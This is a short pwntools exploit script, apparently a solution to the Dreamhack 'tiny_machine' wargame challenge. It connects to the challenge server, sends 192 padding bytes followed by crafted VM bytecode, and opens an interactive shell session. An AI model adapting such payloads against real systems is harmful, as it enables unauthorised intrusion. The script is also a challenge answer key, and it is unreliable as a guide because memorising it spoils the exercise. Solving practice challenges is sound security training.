from pwn import *

HOST, PORT = 'host3.dreamhack.games', 20606
# r = process(['python3', 'tiny_machine.py'])
r = remote(HOST, PORT)
payload = b'A'.ljust(192,b'A')
offset = b'\x01'
payload += b'\x02\x02\x1d\x07\x02\x08\x01\x02\x01\x05\x02\x01\x05\x01\xf6\x06\xf4\x02\x00\x01\x02\x02%b\x00\x01\x02\x08\x05\x02\x01\x05\x01\xf6\x06\xf6'%offset
r.sendline(payload)
r.interactive()